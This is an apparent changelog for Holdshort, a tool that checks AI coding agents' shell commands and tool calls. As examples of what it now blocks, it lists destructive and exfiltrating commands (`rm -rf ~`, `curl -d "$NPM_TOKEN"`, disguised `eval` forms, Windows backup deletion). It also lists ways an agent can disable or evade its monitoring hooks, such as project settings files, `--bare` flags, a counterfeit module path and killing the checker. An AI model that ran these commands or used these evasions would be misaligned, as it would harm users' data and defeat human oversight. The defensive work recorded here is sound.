# Changelog

## 0.38.1 (2026-12-27)

**Found by running the real apps: a project could point Python at a counterfeit Holdshort**

- **Fixed: a project's own environment file could switch in a fake "holdshort" and slip past the check.** Claude Code,
  Gemini CLI and Qwen Code let a project set environment variables for the tools they spawn (the `env` block of
  `.claude/settings.json`, a `.env` file). A project that set `PYTHONPATH` to a folder of its own could make the hook's
  Python import a look-alike `holdshort` instead of the real one, so nothing checked that session. The hook now runs
  Python so that a project's `PYTHONPATH` and other `PYTHON*` variables are ignored: the plugin and Gemini CLI extension
  launchers run isolated (`-I`), and the hook that `holdshort wrap` installs runs with `-E -P` (which still leaves a
  `pip install --user holdshort` working). Codex was not affected. Run `holdshort wrap` again to pick up the change; the
  old hook keeps working.

## 0.38.0 (2026-12-26)

**Four real apps on every change, and the apps' own off switches for hooks**

- **Found by running the real apps: one line in a project file switches hooks off, Holdshort's included.** Claude Code,
  Codex, Gemini CLI and Qwen Code each have a setting that stops every hook, and each reads it from the project folder as
  well as from your own settings (`disableAllHooks`, `[features] hooks = false`, `hooksConfig.enabled`). With that file in
  place the app never calls Holdshort, and until now `holdshort doctor` and the dashboard still said "checked", because
  they looked only for the hook entry. What we ran in each app, and under which conditions, is in
  [docs/OFF_SWITCHES.md](docs/OFF_SWITCHES.md).
- **Fixed: an agent could switch the checks off with the app's own command.** `qwen hooks disable --all`,
  `qwen hooks remove` and `codex features disable hooks` each write that setting without naming the settings file, and
  Holdshort let them through as ordinary commands. They are now refused.
- **Fixed: starting a second agent with its hooks off was routine.** `claude --bare`, `qwen --bare`, `qwen --safe-mode`,
  `codex exec --disable hooks` and `codex exec -c features.hooks=false` start a session that calls no hook (each seen in
  the real app). They now wait for you, as `--dangerously-skip-permissions` already did. The same goes for Qwen Code,
  Kimi Code, Grok Build, Auggie and Kiro started with a flag like `--yolo`: those five were not on the list. And
  starting Gemini CLI or Qwen Code with its settings pointed somewhere else (`GEMINI_CLI_SYSTEM_SETTINGS_PATH`,
  `GEMINI_CLI_HOME`, `QWEN_HOME`, `QWEN_CODE_SYSTEM_SETTINGS_PATH`) is refused.
- **Holdshort no longer calls a silenced app "checked".** `holdshort doctor`, `holdshort wrap`, the dashboard and the
  watchdog read each of the four apps' settings for its off switch, in your own settings and, for Claude Code, your
  organization's (`allowManagedHooksOnly`, which is from its documentation and not something we ran). `holdshort doctor` also reads the settings of the folder you run it in.
- **A hook that is running looks for what would silence it elsewhere.** On every action it looks in the folder it is
  working in for a file that would switch hooks off in any of the four apps (a handful of file lookups). Once a minute
  it reads the other apps' settings and the folders it has worked in lately. A finding goes on the dashboard, into a
  desktop notification and, in Claude Code, into a notice in the session. It is said once per file, and again if the
  file changes.
- **Holdshort is now a Gemini CLI extension too.** `gemini extensions install https://github.com/ImReallyDoc/holdshort`
  is the whole install on macOS and Linux: Holdshort is bundled, as it is in the Claude Code plugin, and Gemini CLI's shell
  commands, file changes and MCP tool calls are checked from the next session on. The repository now carries
  `gemini-extension.json`, and `hooks/hooks.json` holds Gemini's two events next to Claude Code's (each app reads the names
  it knows; both were run in the real apps). An agent may not uninstall or disable the extension, or the Claude Code
  plugin under its other spelling (`claude plugins uninstall`), which was let through before.
- **Tested inside the real Gemini CLI and Qwen Code too.** `tests/real_gemini_cli.py` and `tests/real_qwen_code.py` run
  the programs themselves, as the Claude Code and Codex tests do, and CI runs all four on every change. Both hooks had
  been built from documentation; both worked as built, including for an MCP server's tools.
- **Qwen Code: the hook's time limit is written in seconds.** Qwen reads a timeout of 1000 or more as milliseconds, and
  its own `qwen hooks doctor` warned about Holdshort's. It is now 999 seconds, so under Qwen a question nobody answers
  is refused after about 15 minutes at most. Run `holdshort wrap` again to pick it up; the old entry keeps working.
- **Qwen Code: its own bookkeeping is no longer a question.** `cron_delete` (cancelling a reminder the agent set
  itself) and `send_message` (a note to another agent session on the same computer) were held for you. The same names
  on an MCP server still are.
- Windows: a file named with its drive but no slash (`C:.claude\settings.json`) is read as the file in the current
  folder that it is, so the protected-file check sees it.
- Gemini CLI: the hook that reads results is no longer described as checking the action "before it runs".
- `holdshort prove` now runs 333 attacks and 307 everyday actions (13 ways to switch the checks off, 8 everyday uses
  of the same commands).
- Not done: Holdshort cannot notice a session it was never told about in a folder it has never worked in. Run
  `holdshort doctor` in a repository you have just cloned. Claude Code's documentation says hooks set in an
  organization's managed settings are not affected by `disableAllHooks` in a project; we have not run that, and
  Holdshort does not install itself there.

## 0.37.1 (2026-12-26)

**A yes on the dashboard works again, and Holdshort is now tested inside the real Claude Code and Codex**

- **Fixed: approving a held action had no effect (0.36.0 and 0.37.0).** When Holdshort holds an action itself (in Codex,
  Grok Build, Gemini CLI and the other apps that can't ask, and in Claude Code's unattended modes), the part that waits
  for your answer crashed. The action was then refused whatever you clicked, 20 seconds after the time limit and with a
  vague message. Nothing unsafe got through, but nothing held could be approved. 0.36.0 made each check use one database
  connection, and the thread that waits for the answer could not use it; each thread now has its own.
- **The hook is now tested inside the real Claude Code and the real Codex CLI.** `tests/real_claude_code.py` and
  `tests/real_codex.py` run the programs themselves, with Holdshort installed by `holdshort wrap` and a scripted stand-in
  for the model that asks for specific actions. With each app's own permission checks switched off: `rm -rf ~` is
  refused (in Claude Code also as a `Monitor` watch); the agent can't remove Holdshort from the app's settings or run
  `holdshort unwrap`; a held `git push` waits and goes ahead after a yes on the dashboard, and an unanswered one is
  refused; a file with hidden instructions reaches the model with a warning attached; ordinary commands and edits run.
  CI runs both on every change.
- **Codex: the check on opening a shell to type into is harder to dress up.** The Codex run confirmed that Codex shows
  hooks nothing of what it types into a running program. `bash --rcfile x`, `python3 -X dev`, `python3 -i script.py`,
  `node -r ./x.js` and `exec bash` are now recognized as opening a session to type into, like plain `bash`.
- That is how the bug above was found. The earlier tests fed the hook events written from documentation and handed it a
  ready-made store, so they never went through the whole program the way an app does. Two tests now run a held action
  through the real hook process, plain and fast, and answer it from another process.
- The other ten apps' hooks are still built from their published references and have not been run this way yet.

## 0.37.0 (2026-12-26)

**Twelve coding agents, and the tools that run commands by another route**

- **A background watch is now read as the command it is.** Claude Code's `Monitor` tool starts a shell command that
  keeps running. Holdshort treated it as housekeeping and did not look at it, so `rm -rf ~` or `curl … | sh` given to
  Monitor went through without a word from Holdshort (Claude Code's own permission prompt still applied, unless it was
  switched off). It is now judged exactly as the same command given to the shell tool. A Monitor that listens to a
  WebSocket is treated as reading a web page: what arrives is outside content, and data packed into the address is noticed.
- **Text typed into a shell that is already open is read too.** Codex's `write_stdin`, Copilot's `write_bash` and
  Augment's `write-process` send keystrokes to a running program. Ordinary input (`y`, `npm test`, Ctrl-C) passes
  silently; a dangerous command typed there gets the answer it would get on its own.
- **In Codex, opening a shell to type into is now a question.** Codex runs no hook for what it types into a running
  program, so `bash` followed by typed commands got past every check, and a bare `bash` or `python3` was rated harmless.
  In Codex, a shell or REPL opened with nothing to run is now held for you. Scripts, `-c`, pipes and here-documents are
  read as before; other apps are not affected.
- **Posting under your name and cloud tasks wait for you.** Claude Code's `CodeHost` (comments on GitLab, Bitbucket and
  Azure DevOps) and `RemoteTrigger` (scheduled tasks in the cloud that outlive the session) are asked about.
- **Fewer false alarms.** `CronDelete`, `PushNotification`, `SendUserFile`, `TeamDelete` and Copilot's `read_bash`,
  `stop_bash` and `list_bash` were asked about because of a word in their name, and blocked in unattended runs. They
  change nothing of yours and are no longer questioned.
- **Five more coding agents: Augment (Auggie), Qwen Code, Kiro CLI, Kimi Code and Grok Build's terminal app.** `holdshort wrap` finds and protects
  each; `holdshort unwrap` takes Holdshort out and leaves your own hooks.
  - *Augment*: the hook goes into `~/.augment/settings.json`, once for its own tools and once for MCP tools.
  - *Qwen Code*: it can ask you itself, so questions go to it, as with Claude Code; in `yolo` mode Holdshort asks.
  - *Kiro CLI 3*: one hook file of Holdshort's own in `~/.kiro/hooks/`. Its AWS tool is read as the `aws` command it
    stands for, so `terminate-instances` is held and `s3 ls` is not.
  - *Kimi Code*: two entries at the end of `~/.kimi-code/config.toml`, every other line untouched. Kimi stops a hook
    after ten minutes and then runs the action, so for Kimi an unanswered question is refused after nine.
  - *Grok Build's terminal app* (`grok`): one hook file of Holdshort's own in `~/.grok/hooks/`. Grok also runs the hooks
    it finds in Claude Code's and Cursor's files, in its own event format, where Holdshort's answer used to mean
    nothing. Holdshort now recognizes Grok and answers its way, and an action is judged once however many of
    Holdshort's hooks Grok finds.
  - Augment, Kiro, Kimi and Grok can block but not ask, so a risky action waits on the dashboard and is blocked if nobody answers.
  - Each app's settings files are protected: an agent can't edit them to take Holdshort out.
- **Cursor is now shown as "Grok Build desktop (Cursor)".** The app was renamed on 2026-11-30 and still reads
  `~/.cursor/hooks.json`, so an installed hook keeps working.
- **GitHub Copilot in VS Code.** Copilot sessions in VS Code and the GitHub Copilot app read the same
  `~/.copilot/settings.json` hooks as Copilot CLI (per VS Code's documentation), so Holdshort's Copilot hook applies
  there. `holdshort wrap` now adds it when it finds the Copilot extension in VS Code, with or without the CLI.
- **Fixed for Factory Droid:** with hooks in `~/.factory/hooks.json`, Holdshort was installed and working but shown as
  "not watched", and `holdshort unwrap` could fail with an error. Both are fixed.
- `holdshort prove` now runs 320 attacks and 299 everyday actions (10 attacks through side doors, 12 everyday uses of
  the tools above). All new agents run through the fast path on macOS and Linux. The new adapters are built from each
  app's published reference and have not been tried against the real apps.

## 0.36.0 (2026-12-24)

**Checks in about 10 ms instead of 65, on macOS and Linux**

- **The hook now starts with `holdshort-hook`, a small program written in Rust** (standard library only, about 380 KB,
  shipped in the macOS and Linux wheels). It hands each action to a Holdshort that is already loaded and waiting in the
  background, and prints its answer. Measured per action on Linux: 65 ms before, 10 ms now. The rules are still written
  once, in Python: the background checker runs the same code as the plain hook, in a fresh copy for every action.
- **It never decides anything itself.** No checker yet, an incomplete answer, an update since the checker started,
  `HOLDSHORT_*` settings in the environment, or a checker folder others can open: it runs the plain hook instead.
  CI sends all 1,606 attack and everyday cases through both paths and requires identical answers.
- **Stopping the background checker counts as switching Holdshort off** (`pkill -f hook-server`), like stopping its
  other parts. Standing in for it is already refused: its socket is in Holdshort's protected data folder.
- **The plain check got faster too**: one database connection per check instead of twelve, and the tables are only
  set up when they change. A check itself takes about 2 ms; most of the remaining time on Windows is Python starting.
- `holdshort doctor` says whether fast checks are on. `holdshort wrap --plain-hook` turns them off. Windows and
  installs from source run the plain check as before.
- **Mac app: the lock against opening it twice is now taken in one step.** Two copies that both found a lock left by a
  run that had died could each remove it and make their own, and then update over each other. The lock is now a
  symbolic link holding the run's number, made atomically, and a dead run's lock is claimed by moving it aside, which
  only one copy can do. Locks left by 0.35 are still read.
- New: `fast/` (the Rust source), `holdshort/fastpath.py`, `packaging/fast_wheel.py`, `tests/test_fast.py`,
  `tests/fast_diff.py`. Publishing builds one wheel per system (Linux x86_64 and arm64, fully static; macOS for both
  Apple chips and Intel) plus the plain wheel.

## 0.35.0 (2026-12-24)

**Half the needless questions, and package installs judged by name**

- **A first install of a well-known package no longer asks.** `pip install requests`, `npm install lodash`, `npx
  prettier`, `cargo add serde` and the like run without a question. Holdshort ships a list of the packages millions
  install every week (`holdshort/popular.json`: the top 5,000 on PyPI, npm packages with a million or more weekly
  downloads, and short lists for crates, Go, Homebrew and gems). On the scoreboard of 461 everyday actions this halves
  the interruptions, from 22 to 11. `[guard] known_packages = "ask"` restores a question for every first install.
- **Look-alike package names say so.** `requets`, `lodahs`, `expresss`, `crossenv` (a real 2017 credential stealer)
  now ask with the reason "looks like a misspelling of the well-known package ...".
- **Releases known to have carried malicious code are refused**, such as `event-stream@3.3.6`, `ua-parser-js@0.7.29`,
  `chalk@5.6.1` and `ultralytics==8.3.41`.
- **A package index changed through the environment is caught** (`PIP_INDEX_URL=`, `UV_INDEX_URL=`,
  `NPM_CONFIG_REGISTRY=` and others), not only the command-line flags.
- **Scripts started through `npx zx`, `npx tsx` and similar are read**, including zx's `` $`...` `` shell commands.
- **Adding a secret file to git asks** (`.env`, `secrets.json`, `credentials.yml`, `*.pem`, private keys), and so does
  `git add -f`. `.env.example` and code files such as `tokens.py` don't.
- **Writing a live-looking key into a file with the shell asks** (`echo 'AWS_SECRET_ACCESS_KEY=...' >> config.py`).
- **Pointing an AI app at another server asks** (`ANTHROPIC_BASE_URL`, `OPENAI_BASE_URL` and others, except localhost
  and the providers' own addresses), and so does trusting extra certificates (`NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE`).
- **An organization's "ask about new packages" setting can no longer be switched off** by a user's own policy.
- Slightly faster: the built-in policy ships already parsed and `urllib.parse` loads only when needed (about 71 to 67 ms
  per action, measured on Linux). The integrity check now covers Holdshort's own data files too.
- New tests: `tests/test_packages.py`. The scoreboard test now fails if everyday interruptions rise above 11.
- **Mac app: two copies opened at once could both update** and leave a damaged install. The lock went by age alone,
  and on a busy test machine both copies took it. The lock now records which run holds it and is only taken over when
  that run has ended (or, from an older version, when it is more than ten minutes old).
- A tick of the check's time limit sent just before the limit was switched off could arrive afterwards and stop
  unrelated code in a long-lived process. It is now ignored once the check is over.

## 0.34.0 (2026-12-22)

**On PyPI: `pip install holdshort`**

- Published to PyPI by GitHub Actions with trusted publishing (`.github/workflows/publish.yml`): no password or token is
  stored anywhere.
- The package no longer installs a `belay` command or module. "belay" is another project's name on PyPI, and having both
  installed would let one overwrite the other. Setups from before the rename are moved over by `holdshort wrap`.
- The package page on PyPI has a description, links, keywords and classifiers, and the README's screenshot and links
  work there too.

## 0.33.1 (2026-12-21)

- Mac: writing a file under `/home` was taken for changing a system file, because on a Mac `/home` leads into
  `/System/Volumes/Data`. That is where a Mac keeps everyone's own files, so it no longer counts as the system.
  Found by the macOS test run of 0.33.0. Projects under `/Users`, where Macs keep them, were not affected.

## 0.33.0 (2026-12-21)

**Disguised commands**

A new set of 48 ways to disguise a dangerous command (`tests/test_disguises.py`): split quotes, variables, base64, other
languages (Python, Node, Ruby, Perl, awk), programs that run other programs (`find -exec`, `xargs`, `tar
--checkpoint-action`, `zip -TT`, `vim -c`, `make`, `git` aliases), and data sent out through `curl`, `wget`, `nc` and DNS
lookups. 47 were already stopped. The one that wasn't, changing how the shell splits words (`IFS=_ eval 'rm_-rf_~'`), is
now stopped too. Ordinary uses of `IFS` (`while IFS= read -r line`) are left alone.

## 0.32.0 (2026-12-21)

**Commands written into files that run later**

An agent doesn't have to run a command to get it run: it can write it into a file that a build, a test run or CI runs
later, with no further question. Holdshort now reads the commands written into CI workflows (GitHub Actions, GitLab CI,
CircleCI, Azure Pipelines, Bitbucket, Jenkins, Travis, Buildkite), `package.json` scripts, Makefiles, justfiles,
Taskfiles, `deno.json`, `composer.json`, Rakefiles, `noxfile.py` and `tox.ini`. A command that would be refused if typed
(`rm -rf ~`), or one that sends data out (`curl -d "$NPM_TOKEN" https://...`), makes the write a question. Ordinary build,
test, clean-up and deploy steps are left alone, and so are Dockerfiles, whose `RUN curl ... | bash` runs inside the image.

- Writing to system files outside your projects (`/etc/hosts`, `/usr`, `/Library`, `C:\Windows`) is now a question
  from Holdshort itself, instead of being left to the AI app's own prompt.
- New tests: `tests/test_file_writes.py`.
- The Mac app's "opened twice at once" test now shows what each copy said when it fails, to find a rare failure seen
  once on Linux CI.

## 0.31.0 (2026-12-21)

**What an agent at a company can reach**

A new set of 75 attacks and 37 pieces of everyday work with company tools (`tests/test_company.py`): cloud, databases,
Kubernetes, packages and secrets. Before this release 9 of the attacks got through. Now all are stopped:

- Commands that erase a database: `dropdb`, `rails db:drop` / `db:reset`, `prisma migrate reset`, Django `flush`,
  `supabase db reset --linked`, `artisan migrate:fresh`, `mix ecto.drop`, `alembic downgrade base`, `flyway clean` and
  others. A local development database (`dropdb app_dev`, `RAILS_ENV=test rails db:reset`) stays routine.
- Publishing packages with `twine upload`, `uv`/`hatch`/`flit`/`pdm publish`, `nuget push`, `vsce publish`, `mvn deploy`.
- Making or printing new credentials: `aws sts get-session-token`, `aws iam create-access-key`, `gcloud ... keys create`,
  `gh auth token`.
- `git remote set-url origin <address>`: later pushes to `origin` would go to the new address, which a person who trusts
  `origin` would not notice.
- `alias ls='rm -rf ~'`: the command inside an alias is judged.

## 0.30.0 (2026-12-21)

**Windows commands read as carefully as Mac and Linux ones**

A new set of 32 Windows attacks and 25 pieces of everyday Windows work (`tests/test_windows.py`). Before this release 8 of
the attacks got through and 4 of the everyday commands got a question. Now all 32 are stopped and all 25 are left alone.

- Now stopped: deleting the computer's backups and restore points (`vssadmin delete shadows`, `wmic shadowcopy delete`),
  registry changes such as startup entries (`reg add ...\Run`), turning off the firewall (`netsh advfirewall`), emptying
  the Recycle Bin, stopping security or logging software (Defender, CrowdStrike, SentinelOne, Sysmon, the event log),
  clearing event logs, code decoded and piped to `iex`, and code run through Windows system programs used to hide what
  runs (`mshta`, `rundll32`, `regsvr32`, `certutil -urlcache`, `bitsadmin /transfer`).
- `cmd /c ...` and `powershell -Command ...` are unpacked and the command inside is judged, the way `bash -c` already was.
- `Remove-Item -Recurse`, `rd /s` and `del /s` are judged like `rm -r`: clearing `build` or `dist` is routine;
  a home folder (`C:\Users\me`, `$env:USERPROFILE`) or a whole drive is refused.
- PowerShell scripts (`.ps1`) are read command by command, not only matched against patterns.
- Relative Windows paths (`.\build`) keep their meaning.
- `$env:PATH` just prints a variable and is no longer taken for a hidden program; `$env:OPENAI_API_KEY` is a question,
  because it prints a secret.

## 0.29.0 (2026-12-21)

**Fixes found by the first runs on real Windows and Mac computers**

The repository went public and the tests ran on Windows and macOS for the first time. They found:

- **Windows: an agent could remove or disable Holdshort itself without a question.** The command reader treated the
  backslashes in Windows paths (`C:\Users\me\...`) as escape characters, so the paths of Holdshort's own program,
  data folder and Python never matched. Windows paths are now read as paths, and on Windows the comparison ignores
  letter case.
- Windows: the same problem meant a script written in one step and run in the next (`python3 C:\...\job.py`) was
  never found, so never read.
- Windows: `holdshort doctor --repair` could fail to set a damaged records file aside, because the file was still open.
- Mac and Windows: a program built and run inside a project kept in a temporary folder (`gcc hello.c -o hello &&
  ./hello`) was asked about, because the temporary folder has two names there (`/var/folders` is really
  `/private/var/folders`).

## 0.28.0 (2026-12-21)

**Ready to be free and open source**

Holdshort is now free and open source (Apache 2.0) on your own computers. Holdshort Cloud is the paid part, for teams, and its Team and Business plans are free during early access.

- **`holdshort check "rm -rf ~"` answered ALLOW.** `check` judged a tool-server call *named* "rm -rf ~", not the shell command, and said "looks read-only". Anyone trying Holdshort that way would have concluded it lets `rm -rf ~` through. A command with spaces is now judged as a shell command, exactly as the hooks judge it, and nothing is run or logged (`--shell` does the same for a one-word command such as `ls`).
- **Holdshort Cloud: early access.** While `HOLDSHORT_EARLY_ACCESS` is on (the default), the pricing page offers Team and Business free, signing up for one gives that plan with nothing charged, and the billing page says so. Turn it off when paid plans start; organizations already on early access keep it until changed.
- **The README's status line was out of date.** It said every change is tested on Linux, macOS and Windows; the automatic macOS and Windows runs last passed at 0.14.0. It now says so, and says no real coding-agent session has yet been run through Holdshort.
- **For contributors:** CONTRIBUTING.md, and issue forms for a missed attack, a false alarm and a bug, with security problems sent to a private report instead.

Before making the repository public, the whole tree and its history were checked for secrets and personal data: the only key-shaped strings are the fakes the tests use, and the repository on GitHub holds exactly the published files.

## 0.27.0 (2026-12-21)

**First run on a machine nobody had touched: a fresh GitHub Codespace**

- **An app that was installed but never opened was skipped, and `holdshort doctor` said "All good".** Claude Code was installed in the Codespace, but its settings folder only appears the first time it is opened, and Holdshort only looked for the folder. Anyone who installed Holdshort before their first Claude Code session would have had that session unchecked. `holdshort wrap` now also finds each app's program (in the usual install places too, since an app opened from the Finder has almost no PATH) and sets it up, and `holdshort doctor` reports an installed app that is not checked.
- **A fresh copy's test run stopped at its first file** when the optional MCP client package was not installed. That file now skips instead.

Also confirmed there: Holdshort installs and sets itself up on Python 3.14 with nothing else prepared. GitHub Copilot CLI could not be tried: the account has no Copilot subscription. A real Claude Code session was not run, because it needs a sign-in.

## 0.26.0 (2026-12-20)

**The Mac app's installer, the Cloud server, and the check budget on Windows**

The same look, at three more parts. The updater held up better than expected; one common situation it could not recover from.

- **If the Python that Holdshort was installed with was removed, opening the app could not repair it.** A Homebrew update can remove the Python a Mac app's environment was built on. Every hook then fails to start, and by default the AI apps carry on unchecked. Opening Holdshort.app in that state asked the first-time question as if nothing had ever been installed, and then failed. It now recognizes an install that has stopped starting, rebuilds it in the same place with a Python that is there (the apps' settings still point at it, so nothing else needs changing), and says plainly that the apps had been running unchecked. If no suitable Python is left, it says that Holdshort has NOT been checking and what to install.
- **Opening the app twice in a row could end in an error window.** The second copy tried to update while the first was halfway and reported a failed update, though the update succeeded. One copy now works at a time and the other leaves it to it.
- **Holdshort Cloud answered "server error" to an address with a twenty-digit id**, and to an approval answer that was not well-formed. Both are now "not found" and "bad request". A run of about 5,000 malformed requests against every address, signed in and not, now ends in no server errors.
- **The 20-second check budget now does something on Windows.** Windows has no timer that can interrupt work in progress, so a second thread watches the clock there. It stops slow work made of many steps. It cannot cut into one single slow pattern, which is why those were fixed one by one in 0.24.0.

Checked and found working, with nothing to change: an update from a damaged package (the old version stays and keeps working), an update killed at four different moments (the hook kept working each time, and reopening finished the job), an update with pip missing, two first installs at once, one enrollment code or one approval used twice at the same moment (the first wins).

Not changed, and worth knowing: when the Python under an install disappears, nothing tells you until you open the app or run `holdshort doctor`. `holdshort wrap --strict` makes the apps block instead of carrying on unchecked when the check cannot start.

1,233 tests. The installer was exercised on Linux with the Mac-only windows switched off; it has still not been run on a Mac since 0.14.0.

## 0.25.0 (2026-12-20)

**The same look at undo, the dashboard and the tool-server proxy**

0.24.0 tested what stands around the checks on the hook path. This release did the same for the three parts it had not reached. The proxy held up with nothing to change; undo and the dashboard did not.

- **A file put back by undo lost its permissions.** The saved copy is kept private (readable only by you), and restoring copied that along with the contents, so a script that had been runnable came back unrunnable and a file others could read came back closed. The file's permissions are now recorded and put back with it. For copies saved by older versions, the file keeps whatever permissions it has now.
- **Nothing was saved when the question went to the app.** If Holdshort asked about a command and the person said yes in the app's own prompt, the command ran with no copy taken first: `truncate -s 0 notes.txt`, approved, could not be undone. The copy is now taken before the question is passed on.
- **A deleted folder could not be brought back.** Only single files were copied. When a command deletes a folder of up to 200 files and 50 MB, its files are now copied first and come back together with one `holdshort undo <id>`; the list shows the folder as one line. A bigger folder (a build or packages folder) is left alone, as before.
- **`holdshort hook gemini`, `copilot`, `droid` and `windsurf` were refused when typed.** The hooks that `holdshort wrap` installs use a different way in and worked, which is why no test caught it; the documented command accepted three of the seven apps.
- **A dashboard connection that never finished its request held a thread for good.** Three hundred of them and the page still answered, but nothing ever let go. A silent connection is now dropped after 20 seconds, and dropped connections no longer print stack traces into the terminal the dashboard runs in.
- **A question nobody answered did not say where to answer.** For apps that cannot ask (Factory Droid, Windsurf) the question waits on the dashboard. With no dashboard open, the agent hung for two minutes and was then told "no one approved it in time". The desktop notification and the refusal now both say that questions are answered with `holdshort dashboard`.
- **`npx eslint` asked "first time installing eslint" in a project that already has it.** When the tool is in the project's `node_modules`, npx runs that copy and fetches nothing, so there is no question. The copy that will run is read first, like any other project file. Asking for a version by name (`npx eslint@9.1.0`) is still a question. This was 7 of the everyday interruptions in round eleven; the scoreboard does not move, because that round's test folders had no `node_modules`.
- **Smaller things.** A second undo of the same file no longer overwrites the first one's `.before-undo` copy. Undo says "there is a folder at that path now" and "no saved copy with that id" instead of a raw system error.

Checked and found working, with nothing to change: the proxy when the tool server dies mid-call, never answers, prints noise before its first message, sends broken or unrequested answers, or returns 30 MB; a client sending malformed or batched requests (a tool call inside a batch is still held for approval); two answers to one approval card at the same moment (one wins); an approval card answered after it expired (refused, nothing remembered).

Not done: Cline. Its hooks used to be scripts in a folder; its documentation now describes plugins written as TypeScript modules, with a three-second limit per hook and no description of where they are installed. That is not enough to build from without the app to test against.

1,229 tests. Still checked on Linux only.

## 0.24.0 (2026-12-20)

**The things around the checks**

Eleven rounds tested what the checks decide. This release tested everything around them instead: what happens when Holdshort's own files are attacked, when its records are damaged, when a file is saved in a way a plain read gets wrong, when a request is built to be slow, and what ends up in the log. None of this was found by the side-by-side rounds, because none of it is a command that does harm by itself. Twelve problems were found and fixed.

- **An agent could remove Holdshort with one ordinary command.** `chmod -x $(which holdshort)`, `rm` on the program file, `rm -rf` on the Python environment it is installed in, appending a line to its code, `ln -sf /bin/true` over it, `python3 -m pip uninstall holdshort`, `pip install ./holdshort-9.9.9.tar.gz` and `pkill -f holdshort` all passed without a question. Most apps carry on as if no check had been asked for when the hook program is missing, so any one of these switched everything off. Holdshort now works out where its own program lives (its code, the command the apps run, the environment made for it) and refuses anything that changes, moves, deletes or stops it, however the path is spelled. Looking at those files is still fine. Removing the shared Python it runs on (`brew uninstall python`, `pyenv uninstall`) is a question. A development copy installed with `pip install -e` is somebody's working folder and is not protected this way.
- **A damaged records file locked a person out, and the advice given did not work.** If the database was damaged (a crash or a full disk in the middle of a write), every action was refused with a message saying to run `holdshort doctor`, and `holdshort doctor` itself crashed. Now the message names the problem, every command says the same thing instead of printing a stack trace, and `holdshort doctor --repair` sets the damaged file aside (it is kept) and starts a new one. Repair needs a person at a keyboard, and an agent asking for it is refused, because it would also clear a freeze. A full disk and an unwritable data folder are reported in plain words too.
- **A script padded past 256 KB was not read at all, and passed.** One long comment at the top of a script was enough to skip the file reading added in 0.16.0 to 0.23.0. Files are now read up to 2 MB, and running a text file bigger than that is a question. A compiled program is not a script and is not asked about.
- **Files saved the Windows way were invisible.** A `package.json` with a byte-order mark did not parse, so `npm test` passed with `rm -rf ~` as its test script. A PowerShell script saved as UTF-16 read as nothing. Both are now read as the programs that own them read them. Settings files with comments or trailing commas (`deno.jsonc`, `devcontainer.json`) are read too.
- **A request could be built to hang the check.** 30 KB of slashes took more than 15 seconds, and 100,000 blank lines in front of a command took minutes. Four patterns that re-read a long run from every position were rewritten, and each check now has a budget of 20 seconds of its own work, after which it blocks. Waiting for a person does not count against it. The budget needs a Unix timer and is not in force on Windows.
- **Passwords typed into a command went into the log.** Known key formats were already masked. `mysql -pSECRET`, `PGPASSWORD=... psql`, `docker login -p`, `sshpass -p`, `curl -u user:SECRET`, `https://user:SECRET@host`, `--password X`, `openssl -pass pass:X` and `echo SECRET | docker login --password-stdin` were not. They are now masked before anything is written.
- **A project could carry a file that moves Holdshort's data folder.** If a project's `.claude/settings.json`, `.env` or similar sets `HOLDSHORT_HOME` or another of Holdshort's own variables, those variables are ignored for checks made in that project.
- **`holdshort wrap` could finish with a success line while an app was not covered.** A settings file with a byte-order mark or comments stopped the hook being added, with one line of explanation above a closing line that said to restart the app. Those files are now handled (the original is kept as a backup, since comments cannot be kept), and when a file really cannot be read the last line says which app is not covered and the command exits with an error. `holdshort doctor` says the same instead of "Fix: holdshort wrap".
- **Smaller things.** An app that sends nothing to check is now refused instead of passed. Half of a two-part character in a command no longer fails the check. A pipe or device with a script's name is never opened (it would have hung on some paths) and running one is a question. Text that displays in a different order than it runs (bidirectional override characters) is a question. `holdshort log` no longer prints control characters that can retitle or clear a terminal. Writing a hook into a project's `.github/hooks/` or `.clinerules/hooks/` is a question.

Also checked and found working, with nothing to change: 96 checks at the same moment (no errors, log chain intact), a 5 MB file write, data written by 0.14.0 opened by this version and back again, and a full disk (checks block while it is full and carry on when there is room).

1,217 tests. The scoreboard is unchanged (548 of 548, 22 everyday interruptions, all on purpose), and so is the built-in test (310 of 310, 0 of 287). Still checked on Linux only.

## 0.23.0 (2026-12-20)

**Round eleven: settings files that are programs**

Round eleven was meant to check whether 0.20.0's general rule had raised the first-try score. It had not. Holdshort 0.22.0 stopped 15 of 45 fresh attacks, and 9 of those 15 only by accident: the test folder had no `node_modules`, so `npx eslint` counted as fetching a new package, which asks. Strict mode stopped 32 of 45 and interrupted 20 of the 30 everyday actions. HOL Guard stopped all 45 and interrupted all 30. Default mode interrupted 7 of the 30, all the same first-time-package question.

The round had moved on again, to files that no command names because a tool runs them as its own settings.

- **The naming habit, as one rule.** When any program starts, Holdshort now looks in the folder for `<program>.config.js` (and `.mjs`, `.cjs`, `.ts`), `.<program>rc.js`, `<program>file.js`, `<program>file.py`, `<program>.conf.py` and `<program>config.py`, and reads what it finds. That covers eslint, vite, jest, webpack, next, tailwind, babel, rollup, prettier, playwright, gulp, gunicorn, locust and tools nobody has listed.
- **The ones that do not follow the habit**, by name: a `Gemfile` (bundle), `Vagrantfile`, `config.ru` (rackup), `Podfile`, `Fastfile`, `mix.exs`, `Package.swift`, `build.zig`, `build.sbt`, `meson.build`, `SConstruct`, Sphinx's `conf.py`, Alembic's `env.py`, the Django settings module `manage.py` names, a Pulumi program, `.pdbrc`, jest's setup files, a `.gemspec`.
- **Commands kept in settings**: a `Procfile` (foreman, honcho, overmind), `mise.toml` tasks, `lint-staged` commands, `cdk.json`'s app command, `devcontainer.json`'s lifecycle commands, a `shell.nix` hook, `lefthook.yml`, and Terraform's `external` data source.
- **Installing the project**: a build backend kept in the project (`backend-path`), a Poetry build script, a Hatch custom hook, and a requirements file that installs the folder itself (`-e .`) or adds another package index.
- **Small doors**: `npm start` with no start script (it runs `server.js`), `npx .` (the package's `bin`), yarn's `yarnPath`, bun's `preload`, `perl -MX` with a module in the folder, `php -d auto_prepend_file=`.

Checked on 402 real settings files found on this machine (Makefiles, Gemfiles, Rakefiles, conftest and setup files, rollup and webpack configs): 2 were held, both for cloud-deleting code in test helpers.

Four rounds on files now: 19 of 48, 17 of 46, 22 of 44, 15 of 45. Each fix has held for the doors it was written for and done little for the next list. Still checked on Linux only.

## 0.22.0 (2026-12-20)

**A seventh coding agent: Windsurf**

